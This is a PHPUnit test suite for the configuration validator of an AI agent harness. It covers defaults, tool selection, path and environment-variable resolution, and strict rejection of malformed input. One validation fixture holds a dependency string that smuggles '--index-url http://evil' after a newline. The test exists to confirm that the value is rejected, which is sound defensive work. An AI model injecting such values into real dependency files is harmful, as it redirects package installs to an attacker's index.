<?php

declare(strict_types=1);

namespace Strands\Tests\Unit;

use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;
use Strands\Harness\Config;
use Strands\Harness\ConfigValidationException;
use Strands\Harness\Defaults;
use Strands\Harness\Options;
use Strands\Memory\MemoryManager;
use Strands\Session\SessionManager;
use Strands\VendedMemoryStores\TestMemoryStore;

/** Portable fixtures from both upstream test_config suites at 823eabffa; no factory/model calls. */
final class CurrentHarnessConfigTest extends TestCase
{
    private const DEFAULT_JSON = <<<'JSON'
{"name":"Strands harness","description":"","instructions":"","model":"bedrock/global.anthropic.claude-opus-5","modelModule":null,"effort":"auto","tools":[],"subagents":[],"mcpServers":{},"builtinTools":["shell","read","write","edit","web_fetch","web_search","programmatic_tool_caller","subagent"],"caching":true,"contextManager":"auto","session":true,"skills":true,"memory":true,"memoryStores":[],"plugins":[],"builtinPlugins":["todos","environment"],"interventions":null,"interventionModules":[],"sandbox":null,"agentConfigModules":{},"dependencies":{"typescript":{},"python":[]},"agentConfig":{}}
JSON;

    public function testExactPortableDefaultsAndFreshObjects(): void
    {
        self::assertSame(self::DEFAULT_JSON, Config::define()->toJson());
        self::assertSame(self::DEFAULT_JSON, Config::normalize(new \stdClass())->toJson());
        self::assertSame(self::DEFAULT_JSON, Config::fromJson('{}')->toJson());
        self::assertSame(self::DEFAULT_JSON, Config::normalize(Defaults::config())->toJson());
        self::assertSame('823eabffa8a18de92a781697eafb3c221103169e', Defaults::UPSTREAM_REVISION);
        self::assertSame('auto', Defaults::DEFAULT_CACHING);
        self::assertSame('./.agent/skills', Defaults::DEFAULT_SKILLS_DIR);
        self::assertSame(2, Defaults::DEFAULT_SUBAGENT_MAX_DEPTH);
        $first = Defaults::config();
        $first->dependencies->typescript->package = '^1';
        self::assertSame(self::DEFAULT_JSON, Config::normalize(Defaults::config())->toJson());
    }

    /** @return iterable<string, array{array<string, mixed>|\stdClass, string}> */
    public static function unknownTopLevelKeys(): iterable
    {
        yield 'Python fixture' => [['builtinTool' => ['shell'], 'extra' => 1], 'builtinTool, extra'];
        yield 'TypeScript sorted fixture' => [['zeta' => 1, 'alpha' => 2, 'mid' => 3], 'alpha, mid, zeta'];
        yield 'numeric key' => [(object) ['0' => 1], '0'];
        yield 'ignored value is not validated' => [['extra' => new \DateTimeImmutable()], 'extra'];
        $retired = [
            'thinking', 'webFetchModel', 'webFetchModelModule', 'contextManagement',
            'sessionId', 'sessionDir', 'skillsDir', 'memoryDir', 'memoryManager',
        ];
        foreach ($retired as $key) {
            yield 'retired ' . $key => [[$key => 'x'], $key];
        }
    }

    /** @param array<string, mixed>|\stdClass $input */
    #[DataProvider('unknownTopLevelKeys')]
    public function testUnknownTopLevelKeysWarnAndAreDropped(array|\stdClass $input, string $keys): void
    {
        $warnings = [];
        set_error_handler(static function (int $severity, string $message) use (&$warnings): bool {
            self::assertSame(E_USER_WARNING, $severity);
            $warnings[] = $message;
            return true;
        }, E_USER_WARNING);
        try {
            $config = Config::normalize($input);
        } finally {
            restore_error_handler();
        }
        self::assertSame(['Ignoring unknown agent config keys: ' . $keys . '.'], $warnings);
        self::assertSame(self::DEFAULT_JSON, $config->toJson());
        self::assertSame(self::DEFAULT_JSON, Config::fromJson($config->toJson())->toJson());
    }

    public function testDefineAndJsonDecodeWarnWithoutMigratingRetiredKeysOrLosingKnownValues(): void
    {
        $warnings = [];
        set_error_handler(static function (int $severity, string $message) use (&$warnings): bool {
            self::assertSame(E_USER_WARNING, $severity);
            $warnings[] = $message;
            return true;
        }, E_USER_WARNING);
        try {
            $defined = Config::define(['name' => 'Reviewer', 'thinking' => 'off']);
            $decoded = Config::fromJson('{"name":"Reviewer","thinking":"off"}');
            $defined->toOptions('/project');
        } finally {
            restore_error_handler();
        }
        self::assertSame([
            'Ignoring unknown agent config keys: thinking.',
            'Ignoring unknown agent config keys: thinking.',
        ], $warnings);
        self::assertSame('Reviewer', $defined->jsonSerialize()->name);
        self::assertSame('auto', $defined->jsonSerialize()->effort);
        self::assertArrayNotHasKey('thinking', $defined->toArray());
        self::assertSame($defined->toJson(), $decoded->toJson());
    }

    public function testUnknownTopLevelKeysDoNotRelaxNestedValidation(): void
    {
        $warnings = [];
        set_error_handler(static function (int $severity, string $message) use (&$warnings): bool {
            self::assertSame(E_USER_WARNING, $severity);
            $warnings[] = $message;
            return true;
        }, E_USER_WARNING);
        try {
            Config::define(['extra' => true, 'builtinTools' => ['read' => ['model' => 'x']]]);
            self::fail('Unknown nested tool options must still fail validation.');
        } catch (ConfigValidationException $error) {
            self::assertSame(['builtinTools.read has unknown keys: model. Allowed: media.'], $error->issues);
        } finally {
            restore_error_handler();
        }
        self::assertSame(['Ignoring unknown agent config keys: extra.'], $warnings);
    }

    public function testDefaultConversionOmitsExplicitSearchCachingAndPlugins(): void
    {
        $config = Config::define();
        $options = $config->toOptions('/project', []);
        self::assertInstanceOf(Options::class, $options);
        self::assertEquals([
            'name' => 'Strands harness',
            'model' => Defaults::DEFAULT_MODEL,
            'effort' => 'auto',
            'contextManager' => 'auto',
            'session' => (object) ['dir' => '/project/.agent/sessions'],
            'memory' => (object) ['dir' => '/project/.agent/memory'],
            'skills' => true,
        ], $options->toArray());
        self::assertArrayNotHasKey('builtinTools', $options->toArray());
        self::assertArrayNotHasKey('caching', $options->toArray());
        self::assertArrayNotHasKey('builtinPlugins', $options->toArray());
        self::assertSame(self::DEFAULT_JSON, $config->toJson());
        self::assertEquals($options->session(), $options->toArray()['session']);
        self::assertEquals($options->memory(), $options->toArray()['memory']);
    }

    public function testCompletePortableDefinitionRoundTripsWithoutLoadingItsReferences(): void
    {
        $input = [
            'name' => 'Reviewer', 'description' => 'Reviews changes', 'instructions' => 'Be strict.',
            'model' => 'openai/gpt-5.6-sol', 'effort' => 'high',
            'modelModule' => ['module' => './model.py', 'export' => 'model', 'language' => 'python'],
            'tools' => [['module' => './tool.ts', 'files' => [], 'extra' => ['nested' => [1, 'two']]]],
            'subagents' => [['module' => './agents.py']],
            'plugins' => [['module' => './plugin.ts']],
            'sandbox' => ['module' => './sandbox.py'],
            'memoryStores' => [['module' => './store.ts']],
            'interventionModules' => [['module' => './policy.py', 'dependency' => 'policy>=1']],
            'agentConfigModules' => ['conversationManager' => ['module' => './manager.ts']],
            'builtinTools' => ['*' => false, 'read' => ['media' => false], 'web_fetch' => ['model' => ['module' => './small.py']]],
            'caching' => false, 'contextManager' => 'agentic', 'session' => ['id' => 'review'],
            'skills' => false, 'memory' => ['dir' => 'memory'], 'builtinPlugins' => [],
            'interventions' => ['ask', './policy.cedar'], 'mcpServers' => './mcp.json',
            'dependencies' => ['typescript' => ['package' => '^1'], 'python' => ['package>=1']],
            'agentConfig' => ['maxParallelTools' => 2],
        ];
        $config = Config::define($input);
        $data = $config->jsonSerialize();
        self::assertSame('tool', $data->tools[0]->kind);
        self::assertSame('subagent', $data->subagents[0]->kind);
        self::assertSame('model', $data->modelModule->kind);
        self::assertSame('model', $data->builtinTools->web_fetch->model->kind);
        self::assertSame('memory-store', $data->memoryStores[0]->kind);
        self::assertSame('plugin', $data->plugins[0]->kind);
        self::assertSame('sandbox', $data->sandbox->kind);
        self::assertSame('intervention', $data->interventionModules[0]->kind);
        self::assertSame('agent-config', $data->agentConfigModules->conversationManager->kind);
        self::assertSame([], $data->tools[0]->files);
        self::assertSame([1, 'two'], $data->tools[0]->extra->nested);
        self::assertSame($config->toJson(), Config::fromJson($config->toJson())->toJson());
        self::assertSame($config->toJson(), Config::fromJson($config->toJson(true))->toJson());
        self::assertSame($config->toJson(), Config::normalize($config->toArray())->toJson());
        self::assertEquals($data, json_decode(json_encode($config, JSON_THROW_ON_ERROR)));
        self::assertArrayNotHasKey('kind', $input['tools'][0]);
    }

    /** @return iterable<string, array{string, list<string>}> */
    public static function toolSelections(): iterable
    {
        yield 'omitted' => ['{}', Defaults::BUILTIN_TOOL_NAMES];
        yield 'empty list' => ['{"builtinTools":[]}', []];
        yield 'pinned' => ['{"builtinTools":["read","shell"]}', ['shell', 'read']];
        yield 'empty mapping' => ['{"builtinTools":{}}', Defaults::BUILTIN_TOOL_NAMES];
        yield 'edit defaults' => ['{"builtinTools":{"subagent":false}}', array_values(array_diff(Defaults::BUILTIN_TOOL_NAMES, ['subagent']))];
        yield 'start empty' => ['{"builtinTools":{"*":false,"read":true,"web_fetch":{}}}', ['read', 'web_fetch']];
        yield 'config enables' => ['{"builtinTools":{"*":false,"programmatic_tool_caller":{}}}', ['programmatic_tool_caller']];
        yield 'all off' => ['{"builtinTools":{"*":false}}', []];
    }

    /** @param list<string> $expectedNames */
    #[DataProvider('toolSelections')]
    public function testToolListsPinAndMappingsEditDefaults(string $json, array $expectedNames): void
    {
        $config = Config::fromJson($json);
        $resolved = get_object_vars($config->resolvedBuiltinTools());
        self::assertSame(Defaults::BUILTIN_TOOL_NAMES, array_keys($resolved));
        self::assertSame($expectedNames, array_keys(array_filter($resolved, static fn(mixed $setting): bool => $setting !== false)));
        self::assertSame($config->toJson(), Config::fromJson($config->toJson())->toJson());
    }

    public function testExplicitEmptyValuesRemainDifferentFromOmittedChoices(): void
    {
        $empty = Config::fromJson('{"builtinTools":[],"builtinPlugins":[],"skills":[],"interventions":[]}');
        self::assertSame([], $empty->toOptions('/project')->toArray()['builtinTools']);
        self::assertSame([], $empty->toOptions('/project')->toArray()['builtinPlugins']);
        self::assertSame([], $empty->toOptions('/project')->toArray()['skills']);
        self::assertSame([], $empty->jsonSerialize()->interventions);
        self::assertArrayNotHasKey('interventions', $empty->toOptions('/project')->toArray());
        $mapping = Config::fromJson('{"builtinTools":{},"session":{},"memory":{}}');
        self::assertInstanceOf(\stdClass::class, $mapping->toOptions('/project')->toArray()['builtinTools']);
        self::assertInstanceOf(\stdClass::class, $mapping->jsonSerialize()->session);
        self::assertStringContainsString('"builtinTools":{}', $mapping->toJson());
        $explicitDefaults = Config::define(['builtinTools' => Defaults::DEFAULT_BUILTIN_TOOLS]);
        self::assertArrayNotHasKey('builtinTools', $explicitDefaults->toOptions('/project')->toArray());
        $reordered = Config::define(['builtinTools' => array_reverse(Defaults::DEFAULT_BUILTIN_TOOLS)]);
        self::assertSame(array_reverse(Defaults::DEFAULT_BUILTIN_TOOLS), $reordered->toOptions('/project')->toArray()['builtinTools']);
    }

    public function testEveryPerToolSettingIsPreservedWithoutApplyingRuntimeDefaults(): void
    {
        $json = '{"builtinTools":{"read":{"media":false},"shell":{"description":"Run things"},'
            . '"web_fetch":{"model":"openai/gpt-5-mini","transport":"direct"},"web_search":"exa",'
            . '"programmatic_tool_caller":{"allowedTools":null,"timeout":null},"subagent":{"maxDepth":0}}}';
        $config = Config::fromJson($json);
        $tools = $config->jsonSerialize()->builtinTools;
        self::assertEquals($tools, $config->toOptions('/project')->toArray()['builtinTools']);
        self::assertFalse($config->resolvedBuiltinTools()->read->media);
        self::assertSame('exa', $config->resolvedBuiltinTools()->web_search);
        self::assertNull($tools->programmatic_tool_caller->timeout);
        self::assertSame(0, $tools->subagent->maxDepth);
        $unset = Config::fromJson('{"builtinTools":{"programmatic_tool_caller":{}}}');
        self::assertSame([], get_object_vars($unset->jsonSerialize()->builtinTools->programmatic_tool_caller));
        self::assertSame(2, Config::define(['builtinTools' => ['programmatic_tool_caller' => ['timeout' => 2]]])->jsonSerialize()->builtinTools->programmatic_tool_caller->timeout);
        self::assertSame(2.5, Config::define(['builtinTools' => ['programmatic_tool_caller' => ['timeout' => 2.5]]])->jsonSerialize()->builtinTools->programmatic_tool_caller->timeout);
    }

    public function testDependenciesFillMissingHalvesAndDoNotInstallAnything(): void
    {
        $config = Config::define(['dependencies' => ['typescript' => ['a' => '^1', 'b' => '^1']]]);
        self::assertEquals((object) ['typescript' => (object) ['a' => '^1', 'b' => '^1'], 'python' => []], $config->jsonSerialize()->dependencies);
        self::assertEquals((object) ['typescript' => new \stdClass(), 'python' => ['pkg>=1']], Config::define(['dependencies' => ['python' => ['pkg>=1']]])->jsonSerialize()->dependencies);
        self::assertArrayNotHasKey('dependencies', $config->toOptions('/project')->toArray());
    }

    public function testContextManagerOffAndPythonCustomJsonPipelineAreSupported(): void
    {
        foreach (['off', false] as $value) {
            self::assertFalse(Config::define(['contextManager' => $value])->toOptions('/project')->toArray()['contextManager']);
        }
        $custom = Config::define(['contextManager' => ['stash' => false]]);
        self::assertEquals((object) ['stash' => false], $custom->toOptions('/project')->toArray()['contextManager']);
        self::assertInstanceOf(\stdClass::class, Config::fromJson('{"contextManager":{}}')->jsonSerialize()->contextManager);
    }

    public function testConfigAndOptionsDoNotLeakMutableJsonObjects(): void
    {
        $input = (object) ['session' => (object) ['id' => 'run'], 'agentConfig' => (object) ['metadata' => (object) ['x' => 1]]];
        $config = Config::define($input);
        $input->session->id = 'changed';
        $data = $config->toArray();
        $data['session']->id = 'also changed';
        self::assertSame('run', $config->jsonSerialize()->session->id);
        $options = $config->toOptions('/project');
        $data = $options->toArray();
        $data['metadata']->x = 2;
        $data['session']->id = 'changed';
        self::assertSame(1, $options->toArray()['metadata']->x);
        $session = $options->session();
        self::assertInstanceOf(\stdClass::class, $session);
        self::assertSame('run', $session->id);
        self::assertTrue(new \ReflectionClass(Config::class)->isReadOnly());
        self::assertTrue(new \ReflectionClass(Options::class)->isReadOnly());
    }

    public function testJsonKeepsNestedEmptyAndNumericKeyedObjectsDistinctFromLists(): void
    {
        $config = Config::fromJson('{"agentConfig":{"empty":{},"list":[],"numeric":{"0":false},"values":[null,{},[],1.0]}}');
        $data = $config->jsonSerialize()->agentConfig;
        self::assertInstanceOf(\stdClass::class, $data->empty);
        self::assertSame([], $data->list);
        self::assertFalse($data->numeric->{'0'});
        self::assertInstanceOf(\stdClass::class, $data->values[1]);
        self::assertSame([], $data->values[2]);
        self::assertSame(1.0, $data->values[3]);
        self::assertStringContainsString('"numeric":{"0":false}', $config->toJson());
    }

    public function testBridgePrecedenceMatchesUpstreamWithoutBuildingRuntimeObjects(): void
    {
        $config = Config::define([
            'name' => 'portable name', 'model' => 'openai/example', 'effort' => 'high',
            'caching' => false, 'session' => false, 'memory' => false,
            'agentConfig' => [
                'name' => 'sdk name', 'model' => 'sdk/model', 'effort' => 'low', 'contextManager' => false,
                'description' => 'SDK description', 'instructions' => 'SDK instructions',
                'caching' => true, 'systemPrompt' => null, 'sessionManager' => null, 'memoryManager' => null,
                'maxParallelTools' => 2,
            ],
        ]);
        $options = $config->toOptions('/project');
        $values = $options->toArray();
        self::assertSame('portable name', $values['name']);
        self::assertSame('openai/example', $values['model']);
        self::assertSame('high', $values['effort']);
        self::assertSame('auto', $values['contextManager']);
        self::assertSame('SDK description', $values['description']);
        self::assertSame('SDK instructions', $values['instructions']);
        self::assertSame(2, $values['maxParallelTools']);
        self::assertFalse($values['caching']);
        self::assertNull($options->systemPrompt());
        self::assertFalse($options->session());
        self::assertFalse($options->memory());

        $session = $this->createStub(SessionManager::class);
        $memory = new MemoryManager([new TestMemoryStore(ephemeral: true)]);
        $overridden = $options->withOverrides(sessionManager: $session, memoryManager: $memory);
        self::assertSame($session, $overridden->session());
        self::assertSame($memory, $overridden->memory());
        self::assertSame($session, $overridden->toArray()['sessionManager']);
        self::assertSame($memory, $overridden->toArray()['memoryManager']);
        self::assertFalse($options->session());
        self::assertFalse($overridden->withOverrides(sessionManager: null)->session());
        self::assertFalse($overridden->withOverrides(memoryManager: null)->memory());
    }

    public function testDataDescribingAManagerIsNotPretendedToBeAnExecutableInstance(): void
    {
        $options = Config::define(['agentConfig' => ['sessionManager' => ['id' => 'not a manager']]])->toOptions('/project');
        $this->expectException(\LogicException::class);
        $this->expectExceptionMessage('SessionManager instance');
        $options->session();
    }

    public function testStateDirectoriesSkillsAndCedarPathsResolveLexically(): void
    {
        $config = Config::define([
            'session' => ['id' => ' RUN / X ', 'dir' => './runs/../sessions'],
            'memory' => ['dir' => '~/memory'],
            'skills' => ['.agent/skills', 'https://example.com/SKILL.md', 'http://example.com/SKILL.md'],
            'interventions' => ['  ./policy.cedar  ', '  Read-only.  ', './policy.cedar.bak'],
        ]);
        $options = $config->toOptions('/project', ['HOME' => '/home/test'])->toArray();
        self::assertEquals((object) ['id' => ' RUN / X ', 'dir' => '/project/sessions'], $options['session']);
        self::assertEquals((object) ['dir' => '/home/test/memory'], $options['memory']);
        self::assertSame(['/project/.agent/skills', 'https://example.com/SKILL.md', 'http://example.com/SKILL.md'], $options['skills']);
        self::assertSame(['/project/policy.cedar', '  Read-only.  ', './policy.cedar.bak'], $options['interventions']);
        self::assertSame(['dir' => '~/memory'], get_object_vars($config->jsonSerialize()->memory));
        self::assertSame(['/project/skills'], Config::define(['skills' => 'skills'])->toOptions('/project')->toArray()['skills']);
        self::assertSame('/policy.cedar', Config::define(['interventions' => '/policy.cedar'])->toOptions('/project')->toArray()['interventions']);
    }

    public function testMcpMapsUnwrapExpandVariablesAndResolveCommandWorkingDirectories(): void
    {
        $config = Config::fromJson(<<<'JSON'
{"mcpServers":{"mcpServers":{"remote":{"url":"https://example.com/mcp","headers":{"Authorization":"Bearer ${TOKEN}","X-Client":"${env:CLIENT}"}},"local":{"command":"server","args":["${TOKEN}"]},"relative":{"command":"server","cwd":"tools/.."}}}}
JSON);
        $values = $config->toOptions('/project', ['TOKEN' => 'secret', 'CLIENT' => ''])->toArray();
        self::assertSame('Bearer secret', $values['mcpServers']->remote->headers->Authorization);
        self::assertSame('', $values['mcpServers']->remote->headers->{'X-Client'});
        self::assertSame('/project', $values['mcpServers']->local->cwd);
        self::assertSame('/project', $values['mcpServers']->relative->cwd);
        self::assertSame(['secret'], $values['mcpServers']->local->args);
        self::assertStringContainsString('${TOKEN}', $config->toJson());
        self::assertSame('/project/mcp.json', Config::define(['mcpServers' => './mcp.json'])->toOptions('/project')->toArray()['mcpServers']);
    }

    public function testMissingMcpVariableFailsRatherThanForwardingAPlaceholder(): void
    {
        $config = Config::fromJson('{"mcpServers":{"server":{"url":"${env:MISSING}"}}}');
        $this->expectException(\InvalidArgumentException::class);
        $this->expectExceptionMessage('Environment variable "MISSING" is not set.');
        $config->toOptions('/project', []);
    }

    /** @return iterable<string, array{array<string, mixed>, string}> */
    public static function executableReferences(): iterable
    {
        foreach (['tools', 'subagents', 'plugins', 'memoryStores', 'interventionModules'] as $key) {
            yield $key => [[$key => [['module' => './foreign.py']]], $key . '[0]'];
        }
        foreach (['modelModule', 'sandbox'] as $key) {
            yield $key => [[$key => ['module' => './foreign.ts']], $key];
        }
        yield 'agent config' => [['agentConfigModules' => ['hooks' => ['module' => './hooks.js']]], 'agentConfigModules.hooks'];
        yield 'fetch model' => [['builtinTools' => ['web_fetch' => ['model' => ['module' => './model.py']]]], 'builtinTools.web_fetch.model'];
        yield 'explicit language' => [['tools' => [['module' => 'pkg', 'language' => 'python']]], 'Python'];
        yield 'typescript language' => [['tools' => [['module' => 'pkg', 'language' => 'typescript']]], 'TypeScript'];
        yield 'unspecified runtime' => [['tools' => [['module' => 'pkg']]], 'Executable module loading'];
        yield 'no invented PHP loader' => [['tools' => [['module' => './tool.php']]], 'Executable module loading'];
        yield 'disabled memory still cannot execute refs' => [['memory' => false, 'memoryStores' => [['module' => './store.py']]], 'memoryStores[0]'];
    }

    /** @param array<string, mixed> $input */
    #[DataProvider('executableReferences')]
    public function testReferencesAreValidPortableDataButCannotExecuteInPhp(array $input, string $message): void
    {
        $config = Config::define($input);
        self::assertSame($config->toJson(), Config::fromJson($config->toJson())->toJson());
        $this->expectException(\LogicException::class);
        $this->expectExceptionMessage($message);
        $config->toOptions('/project');
    }

    /** @return iterable<string, array{mixed, string}> */
    public static function invalidConfigs(): iterable
    {
        yield 'root list' => [[], 'agent config'];
        yield 'root null' => [null, 'agent config'];
        yield 'root scalar' => ['x', 'agent config'];

        yield 'blank name' => [['name' => '  '], 'name'];
        yield 'unicode blank name' => [['name' => "\u{00A0}"], 'name'];

        yield 'null description' => [['description' => null], 'description'];
        yield 'null instructions' => [['instructions' => null], 'instructions'];
        yield 'blank model' => [['model' => ''], 'model'];
        yield 'bad effort' => [['effort' => 'turbo'], 'effort'];
        yield 'non-boolean caching' => [['caching' => 'auto'], 'caching'];
        yield 'duplicate tools' => [['builtinTools' => ['read', 'read']], 'duplicates'];
        yield 'unknown tool list' => [['builtinTools' => ['grep']], 'builtinTools[0]'];
        yield 'unknown tool map' => [['builtinTools' => ['grep' => true]], 'unknown keys: grep'];
        yield 'invalid star' => [['builtinTools' => ['*' => 1]], 'builtinTools.*'];
        yield 'tool scalar' => [['builtinTools' => 'shell'], 'builtinTools'];
        yield 'boolean tool config' => [['builtinTools' => ['write' => new \stdClass()]], 'takes no config'];
        yield 'unknown read config' => [['builtinTools' => ['read' => ['model' => 'x']]], 'unknown keys: model'];
        yield 'nullable media' => [['builtinTools' => ['read' => ['media' => null]]], 'builtinTools.read.media'];
        yield 'wrong shell key' => [['builtinTools' => ['shell' => ['model' => 'x']]], 'unknown keys: model'];
        yield 'blank shell description' => [['builtinTools' => ['shell' => ['description' => '']]], 'builtinTools.shell.description'];
        yield 'null shell description' => [['builtinTools' => ['shell' => ['description' => null]]], 'builtinTools.shell.description'];
        yield 'empty fetch model' => [['builtinTools' => ['web_fetch' => ['model' => '']]], 'builtinTools.web_fetch.model'];
        yield 'null fetch model' => [['builtinTools' => ['web_fetch' => ['model' => null]]], 'builtinTools.web_fetch.model'];
        yield 'wrong model ref kind' => [['builtinTools' => ['web_fetch' => ['model' => ['module' => 'x', 'kind' => 'tool']]]], 'builtinTools.web_fetch.model.kind'];
        yield 'bad transport' => [['builtinTools' => ['web_fetch' => ['transport' => 'wget']]], 'builtinTools.web_fetch.transport'];
        yield 'search mapping' => [['builtinTools' => ['web_search' => ['fallback' => 'exa']]], 'builtinTools.web_search'];
        yield 'search vendor' => [['builtinTools' => ['web_search' => 'bing']], 'builtinTools.web_search'];
        yield 'bad allowed tools' => [['builtinTools' => ['programmatic_tool_caller' => ['allowedTools' => 'read']]], 'allowedTools'];
        yield 'blank allowed tool' => [['builtinTools' => ['programmatic_tool_caller' => ['allowedTools' => ['']]]], 'allowedTools[0]'];
        foreach ([0, -1.5, true, '1', INF, NAN] as $index => $timeout) {
            yield 'invalid timeout ' . $index => [['builtinTools' => ['programmatic_tool_caller' => ['timeout' => $timeout]]], 'timeout'];
        }
        foreach ([-1, 1.5, true, '2', null] as $index => $depth) {
            yield 'invalid depth ' . $index => [['builtinTools' => ['subagent' => ['maxDepth' => $depth]]], 'maxDepth'];
        }
        yield 'bad context' => [['contextManager' => true], 'contextManager'];
        yield 'null context' => [['contextManager' => null], 'contextManager'];
        yield 'context list' => [['contextManager' => []], 'contextManager'];
        yield 'nonfinite context' => [['contextManager' => ['stash' => NAN]], 'contextManager.stash'];
        yield 'session auto retired' => [['session' => 'auto'], 'session'];
        yield 'session null' => [['session' => null], 'session'];
        yield 'session list is not object' => [['session' => []], 'session'];
        yield 'session blank id' => [['session' => ['id' => '  ']], 'session.id'];
        yield 'session null id' => [['session' => ['id' => null]], 'session.id'];
        yield 'session null dir' => [['session' => ['dir' => null]], 'session.dir'];
        yield 'unknown session key' => [['session' => ['path' => 'x']], 'unknown keys: path'];
        yield 'memory null' => [['memory' => null], 'memory'];
        yield 'memory blank dir' => [['memory' => ['dir' => '']], 'memory.dir'];
        yield 'stores belong at top' => [['memory' => ['stores' => []]], 'unknown keys: stores'];
        yield 'skills null' => [['skills' => null], 'skills'];
        yield 'skills mixed' => [['skills' => ['ok', 3]], 'skills[1]'];
        yield 'skills duplicates' => [['skills' => ['a', 'a']], 'duplicates'];
        yield 'plugin duplicates' => [['builtinPlugins' => ['todos', 'todos']], 'duplicates'];
        yield 'unknown plugin' => [['builtinPlugins' => ['other']], 'builtinPlugins[0]'];
        yield 'blank intervention' => [['interventions' => ''], 'interventions'];
        yield 'number intervention' => [['interventions' => 3], 'interventions'];
        yield 'interventions mapping' => [['interventions' => new \stdClass()], 'interventions'];
        yield 'missing ref module' => [['tools' => [['kind' => 'tool']]], 'tools[0].module'];
        yield 'ref not object' => [['tools' => ['m']], 'tools[0]'];
        yield 'ref kind null' => [['tools' => [['module' => 'm', 'kind' => null]]], 'tools[0].kind'];
        yield 'ref export null' => [['tools' => [['module' => 'm', 'export' => null]]], 'tools[0].export'];
        yield 'ref export number' => [['tools' => [['module' => 'm', 'export' => 5]]], 'tools[0].export'];
        yield 'ref language null' => [['tools' => [['module' => 'm', 'language' => null]]], 'tools[0].language'];
        yield 'ref language php not upstream' => [['tools' => [['module' => 'm', 'language' => 'php']]], 'tools[0].language'];
        yield 'ref dependency null' => [['tools' => [['module' => 'm', 'dependency' => null]]], 'tools[0].dependency'];
        yield 'ref files null' => [['tools' => [['module' => 'm', 'files' => null]]], 'tools[0].files'];
        yield 'ref files blank' => [['tools' => [['module' => 'm', 'files' => ['']]]], 'tools[0].files[0]'];
        yield 'model ref string' => [['modelModule' => 'openai'], 'modelModule'];
        yield 'sandbox string' => [['sandbox' => 'docker'], 'sandbox'];
        yield 'reference record blank key' => [['agentConfigModules' => [' ' => ['module' => 'm']]], 'agentConfigModules key'];
        yield 'dependencies list' => [['dependencies' => []], 'dependencies'];
        yield 'dependencies unknown' => [['dependencies' => ['php' => []]], 'unknown keys: php'];
        yield 'dependencies null' => [['dependencies' => ['typescript' => null]], 'dependencies.typescript'];
        yield 'dependencies blank key' => [['dependencies' => ['typescript' => ['' => '1']]], 'dependencies.typescript key'];
        yield 'dependencies duplicate python' => [['dependencies' => ['python' => ['a', 'a']]], 'duplicates'];
        yield 'dependencies newline injection' => [['dependencies' => ['python' => ["requests\n--index-url http://evil"]]], 'line breaks'];
        yield 'mcp list' => [['mcpServers' => []], 'mcpServers'];
        yield 'mcp blank path' => [['mcpServers' => ''], 'mcpServers'];
        yield 'SDK config list' => [['agentConfig' => []], 'agentConfig'];
        yield 'nonfinite JSON' => [['agentConfig' => ['x' => INF]], 'agentConfig.x'];
        yield 'non-JSON instance' => [['agentConfig' => ['x' => new \DateTimeImmutable()]], 'agentConfig.x'];
        yield 'nested non-JSON' => [['agentConfig' => ['a' => ['b' => [1, new \DateTimeImmutable()]]]], 'agentConfig.a.b[1]'];
    }

    #[DataProvider('invalidConfigs')]
    public function testStrictValidationNamesInvalidValues(mixed $input, string $path): void
    {
        $this->expectException(ConfigValidationException::class);
        $this->expectExceptionMessage($path);
        Config::normalize($input);
    }

    /** @return iterable<string, array{string}> */
    public static function invalidJson(): iterable
    {
        yield 'syntax' => ['{'];
        yield 'array' => ['[]'];
        yield 'null' => ['null'];
        yield 'scalar' => ['1'];
    }

    #[DataProvider('invalidJson')]
    public function testDecodeRequiresAJsonObject(string $json): void
    {
        $this->expectException(ConfigValidationException::class);
        Config::fromJson($json);
    }

    public function testValidationAggregatesLocatedErrors(): void
    {
        try {
            Config::define(['name' => '', 'effort' => 'turbo', 'tools' => [['kind' => 'tool']], 'session' => ['id' => '']]);
            self::fail('Expected validation to reject every malformed field.');
        } catch (ConfigValidationException $error) {
            self::assertCount(4, $error->issues);
            self::assertSame("Invalid agent config:\n" . implode("\n", $error->issues), $error->getMessage());
            self::assertStringStartsWith('name ', $error->issues[0]);
            self::assertStringStartsWith('effort ', $error->issues[1]);
            self::assertStringStartsWith('tools[0].module ', $error->issues[2]);
            self::assertStringStartsWith('session.id ', $error->issues[3]);
        }
    }

    public function testCyclicJsonIsRejectedWithoutRecursingForever(): void
    {
        $cycle = new \stdClass();
        $cycle->self = $cycle;
        $this->expectException(ConfigValidationException::class);
        $this->expectExceptionMessage('cycle');
        Config::define(['agentConfig' => $cycle]);
    }
}
